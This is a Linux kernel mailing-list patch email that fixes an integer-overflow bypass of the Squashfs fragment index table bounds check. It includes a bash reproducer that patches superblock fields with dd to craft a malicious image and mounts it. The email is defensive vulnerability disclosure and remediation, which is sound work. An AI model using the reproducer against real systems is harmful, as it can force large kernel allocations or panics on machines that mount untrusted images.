Authentication-Results: smtp.subspace.kernel.org; arc=none smtp.remote-ip=188.121.53.81
ARC-Seal: i=1; d=subspace.kernel.org; s=arc20261015; a=rsa-sha256; cv=none;
	t=1796860300;
	b=mFK04VnTy+CdkgZuLO+LllpnZS+d0IQy7e9+hmrlzht7CCOoLVlAv00i4t0bGSgT1oUV
	 p899kptI1GnF/GRK6hrZKVBzjYsUFcC3NO0BBVR1TSsExIPlAlhlqx6QcAKG++HWG/GDI
	 b4+kCOw+ITKGDg+WDOjeaBgcHPXsPeeEaWNFmn+mDHqZ60YjGLJWtcz3P0TTdV0QBvABW
	 in5tjK4Ai1NiUOr27DLkg5bK6fTSBRE9DUC0f9UiwV7p08kE6rLEGwf+0+/0UxoQ5mMZ1
	 G1jGPtiJOoP9d5Z9LnStsuoet/u1XESrzcLk/vkTuSjzjkpoaufEtCqWbeTyhdsaZTA==
ARC-Message-Signature: i=1; d=subspace.kernel.org; s=arc20261015;
	a=rsa-sha256; c=relaxed/relaxed; t=1796860300;
	h=DMARC-Filter:Received:DKIM-Signature:DKIM-Signature:X-CMAE-Analysis:
	 Feedback-ID:X-SECURESERVER-ACCT:From:To:Cc:Subject:Date:Message-ID:
	 X-Mailer:In-Reply-To:References:MIME-Version:
	 Content-Transfer-Encoding:X-CMAE-Envelope;
	bh=SF3A/wZexxJpxRm3QirD4RbdfvqIqLr5v23fVI65GDc=;
	b=0bafgIgHUA1qEFrgx903aclp5bOtTpRcKUF8AyC6iuSzcLizuBcqD9wsa9W5nT0BpQNd
	 a2QdRiClsmy6NAfOO2LCybG3Dg12Pw2eJCO1JkOSnHUqQ7ztvpVQn3ayDBJ8n9ffBKf84
	 9wqXimsVJwDLwkIg9QT6eu6SW8EGoU6JHdu38gd+8p3JXUStCwY51gMRTpWuKuPINraMc
	 yRydlD/TcAW657axxcqVpkRyf98nFTHgWniBlLzcp6cFSLdx6ROHANCKqqxYPvD0HqgZC
	 DKKTOcT7GXe7a7uWmo4jxpBM3VHCjn8ScZVA0edoquPB+12CZa7B0/ij1C02e9ueJkg==
ARC-Authentication-Results: i=1; smtp.subspace.kernel.org; 
	dmarc=pass header.from=squashfs.org.uk;
	spf=pass smtp.mailfrom=squashfs.org.uk;
	dkim=pass header.d=secureserver.net header.i=@secureserver.net header.a=rsa-sha256 header.s=secureserver2 header.b=Up0i17cB;
	dkim=pass header.d=squashfs.org.uk header.i=@squashfs.org.uk header.a=rsa-sha256 header.s=secureserver1 header.b=mIFH3QbV;
	arc=none smtp.remote-ip=188.121.53.81
Received: from sxplsmtpa04-08.prod.sxb1.secureserver.net (sxplsmtpa04-08.prod.sxb1.secureserver.net [188.121.53.81])
	(using TLSv1.3 with cipher TLS_AES_256_GCM_SHA384 (256/256 bits)
	 key-exchange X25519 server-signature ECDSA (prime256v1) server-digest SHA256)
	(No client certificate requested)
	by smtp.subspace.kernel.org (Postfix) with ESMTPS id 69BA4606A69E
	for <linux-kernel@vger.kernel.org>; Wed,  9 Dec 2026 23:51:39 +0000 (UTC)
DMARC-Filter: OpenDMARC Filter v1.4.2 smtp.subspace.kernel.org 69BA4606A69E
Authentication-Results: smtp.subspace.kernel.org; dmarc=pass (p=reject dis=none) header.from=squashfs.org.uk
Authentication-Results: smtp.subspace.kernel.org; spf=pass smtp.mailfrom=squashfs.org.uk
Authentication-Results: smtp.subspace.kernel.org;
	dkim=pass (2048-bit key, unprotected) header.d=secureserver.net header.i=@secureserver.net header.a=rsa-sha256 header.s=secureserver2 header.b=Up0i17cB;
	dkim=pass (2048-bit key, unprotected) header.d=squashfs.org.uk header.i=@squashfs.org.uk header.a=rsa-sha256 header.s=secureserver1 header.b=mIFH3QbV
Received: from avalon.fritz.box ([82.69.79.175])
	by :SMTPAUTH: with ESMTPA
	id bRQyxPP7vdr08bRRUxFYP9; Wed, 09 Dec 2026 23:51:25 +0000
DKIM-Signature: v=1; a=rsa-sha256; c=relaxed/relaxed; d=secureserver.net;
	s=secureserver2; t=1796860286;
	bh=SF3A/wZexxJpxRm3QirD4RbdfvqIqLr5v23fVI65GDc=;
	h=From:To:Cc:Subject:Date:In-Reply-To:References;
	b=Up0i17cBbQYcmeal/LHvovRGmYASoAXpPMc7wuyJ8R4rnqoQ7XruuBlzZ55mtRPYc
	 M7NIKiROyl8G9HrpYDXZSjVUM9aw47B6dSIrbDTp5MYFtmXUanxYMmNVNJCPupzLi+
	 k1VjNbg841xx4LTzI259WYQfMqynugWLgJvs4hXN0aFGtc9hzwW/VMXIWHGV8YO2CO
	 43vsz8oJhTDGJQeS9RHUn+PK/KQOBJD5FiegwFRNJ0TqTgHaft4mgiPhlclGbR0rVj
	 wsjFQSbvX97TRtcDn6kVlx/Bh1oSRGCMilNYeRNXkc9z0O3w2jPXcs5E0zVmt+i9hE
	 UskJV2uJFUhrA==
DKIM-Signature: v=1; a=rsa-sha256; c=relaxed/relaxed; d=squashfs.org.uk;
	s=secureserver1; t=1796860286;
	bh=SF3A/wZexxJpxRm3QirD4RbdfvqIqLr5v23fVI65GDc=;
	h=From:To:Cc:Subject:Date:In-Reply-To:References;
	b=mIFH3QbV6oC3gvL3t1BqZEoLi8o3juhLMMw8NA1PaCty0wjzJ0r/r3CmoDFZ/PPlu
	 z/Yy1LsWSBmZ0lcSI+nTI4ZWoV41BQtEsYhi1Kgxgd7B8qhkHNOWkH7LC37QYAgW5r
	 QTvKZg/w6DlJLsp3FD9F6dT2nyWJ6plYTPqWzMcpOyCKjKIawSK9ulV+dXk0SRGdMX
	 7q38vplYbn8JpOGjKdxz33ermrBvLgNVFpZXYC6XIDjFUTkO5Mneu/uwHd+55Cwc9v
	 osOmMrYPY1I2I/3xVXSHccrlJKPF9q3Z1F7x/TxTY7Ggjt4lj28LUHHwN7WI7Z3iyW
	 yGky0h6Actt2A==
X-CMAE-Analysis: v=2.4 cv=OJiyTiaB c=1 sm=1 tr=0 ts=6b19e97e
 a=84ok6UeoqCVsigPHarzEiQ==:117 a=84ok6UeoqCVsigPHarzEiQ==:17 a=FXvPX3liAAAA:8
 a=F288H1322hZGL3yGUzwA:9 a=UObqyxdv-6Yh2QiB9mM_:22
Feedback-ID: ee2321e1029ac03637a9118997c4193e:squashfs.org.uk:ssnet
X-SECURESERVER-ACCT: phillip@squashfs.org.uk
From: Phillip Lougher <phillip@squashfs.org.uk>
To: linux-kernel@vger.kernel.org,
	akpm@linux-foundation.org
Cc: Phillip Lougher <phillip@squashfs.org.uk>
Subject: [PATCH v5 11/23] Squashfs: fix fragment index table length too large exploit
Date: Wed,  9 Dec 2026 23:50:37 +0000
Message-ID: <20261209235049.821595-12-phillip@squashfs.org.uk>
X-Mailer: git-send-email 2.47.3
In-Reply-To: <20261209235049.821595-1-phillip@squashfs.org.uk>
References: <20261209235049.821595-1-phillip@squashfs.org.uk>
X-Mailing-List: linux-kernel@vger.kernel.org
List-Id: <linux-kernel.vger.kernel.org>
List-Post: <mailto:linux-kernel@vger.kernel.org>
List-Help: <mailto:linux-kernel+help@vger.kernel.org>
List-Subscribe: <mailto:linux-kernel+subscribe@vger.kernel.org>
List-Unsubscribe: <mailto:linux-kernel+unsubscribe@vger.kernel.org>
List-Owner: <mailto:linux-kernel+owner@vger.kernel.org>
Precedence: list
MIME-Version: 1.0
Content-Transfer-Encoding: 8bit
X-CMAE-Envelope: MS4xfH1P+6B5nSsKS6juua9VBT2go8c82YJByPAYn8pcUoyNnsLLH9664+Bx0GAg4l43A5FBfBm+WLqsdY4/W1x/ulzbiuFcBILa/hJGo7tmqfytYhY5rGLD
 alhOFXwKF00TyqxqSBFD+9yGW/OI1Q/Dj4bJImsQmsyarW0Qy1uU+53FpnWtICWbjRSs5IgYOiLdX7JTKFNqR7Q5ki0utgrwGFBN/DLT6aLNXArLW+SwKyQv
 cRHbNzRF9qRf71foOyAKZYrYbBRgLj7ySe1EBDXLDoCiAaKHXWiDoZ5NyIqhFugS

An attacker can manipulate the fragment count and the fragment table
start values in the superblock, and force the code to kmalloc()
a 4 Mbyte memory region, or try to allocate larger values which
will fail with a warning, and which will panic the kernel if panic on
warn is set.

If the allocation succeeds, these invalid values will be caught when the
code tries to read the data from disk, but, this leaves a small time
window where the 4 Mbyte block is allocated before being freed when
the mount of the filesystem fails.

The exploit relies on arithmetic overflow to evade the following sanity
check:

	if (fragment_table_start + length > next_table)

Specifically, the values of fragment_table_start and length can be
chosen so that they overflow an unsigned long long, and so appear less
than next_table.

Typically, the maximum memory that can be allocated with kmalloc() is
4 Mbytes.  So if length is 4 Mbytes, this means fragment_table_start
needs to be 2^64 - 4 Mbytes, to achieve overflow and produce a zero
length.

This value is beyond the end of any block device, because the maximum
block device is 2^63 - 512 in size (LLONG_MAX >> 9 sectors of 512
bytes).

In practice this means such a large value will be caught when the code
immediately after allocation tries to read the data off disk:

 	table = squashfs_read_table(sb, fragment_table_start, length);

However, the code should check for validity before allocating a large
kmalloc() area, because such allocations can cause memory pressure or
cause the kernel to panic.

This commit checks that fragment_table_start is not too large, and
ensures arithmetic overflow does not occur.

Reproducer
=========

The following script if the eploit works, will fail with the mount
error

mount: attempt to access beyond end of device

=================================================================
#!/bin/bash

ARGS="-quiet -no-progress"

finish() {
	popd 2>&1 > /dev/null
	rm -rf $DIR
	exit 1
}

# Create a Squashfs filesystem with a single file.
#
DIR=$(mktemp -d)

pushd $DIR 2>&1 > /dev/null

echo Create the Squashfs filesystem

if ! mksquashfs - img.sqsh -p "/ d 0777 0 0" -p "/file f 0777 0 0 echo hello" $ARGS; then
	echo Failed to create Squashfs filesystem
	finish

fi

# The fragments field (fragment count) in the superblock is at offset
# 16 bytes.
#
# Over-write the fragments count with 268,435,456 little-endian.
# This will make the kernel try to kmalloc() 4 Mbytes to hold the
# fragment index table.
#

# Write 268,435,456 in little-endian format to file
/usr/bin/echo -en "\x00\x00\x00\x10" > file

# Over-write the fragments count in the superblock
echo Over-write the fragments count in the superblock

dd bs=1 seek=16 if=file of=img.sqsh count=4 conv=notrunc status=none

# The fragment table start (start of the index table) in the superblock
# is at offset 80 bytes.
#
# Over-write the value with 2^64 - 4 Mbytes little-endian.
# This value with the index table length will overflow an unsigned
# long long, giving the value 0.  This will evade the sanity check.

# Write 2^64 - 4 Mbytes in little-endian format to file
/usr/bin/echo -en "\x00\x00\xc0\xff\xff\xff\xff\xff" > file

# Over-write the fragment table start in the superblock
echo Over-write the fragment table start in the superblock

dd bs=1 seek=80 if=file of=img.sqsh count=8 conv=notrunc status=none

# Mount the filesystem to /mnt
echo Mount the filesystem to /mnt

# If the eploit works, the mount will fail with
# mount: attempt to access beyond end of device

if ! mount -t squashfs img.sqsh /mnt; then
	echo Mount of Squashfs filesystem failed
	finish
fi

popd 2>&1 > /dev/null

rm -rf $DIR
=================================================================

Signed-off-by: Phillip Lougher <phillip@squashfs.org.uk>
---
v5:
  - Correct reproducer comment, fragment table offset is at 80 bytes.
  - When ensuring fragment_table_start is not too large, do not harden
    the sanity check to check for zero padding between the next table.
---
 fs/squashfs/fragment.c | 3 ++-
 1 file changed, 2 insertions(+), 1 deletion(-)

diff --git a/fs/squashfs/fragment.c b/fs/squashfs/fragment.c
index e945d045d55e..d98bf35f9e23 100644
--- a/fs/squashfs/fragment.c
+++ b/fs/squashfs/fragment.c
@@ -72,7 +72,8 @@ __le64 *squashfs_read_fragment_index_table(struct super_block *sb,
 	 * this check also traps instances where fragment_table_start is
 	 * incorrectly larger than the next table start
 	 */
-	if (fragment_table_start + length > next_table)
+	if (fragment_table_start >= next_table ||
+				length > (next_table - fragment_table_start))
 		return ERR_PTR(-EINVAL);
 
 	table = squashfs_read_table(sb, fragment_table_start, length);
-- 
2.47.3

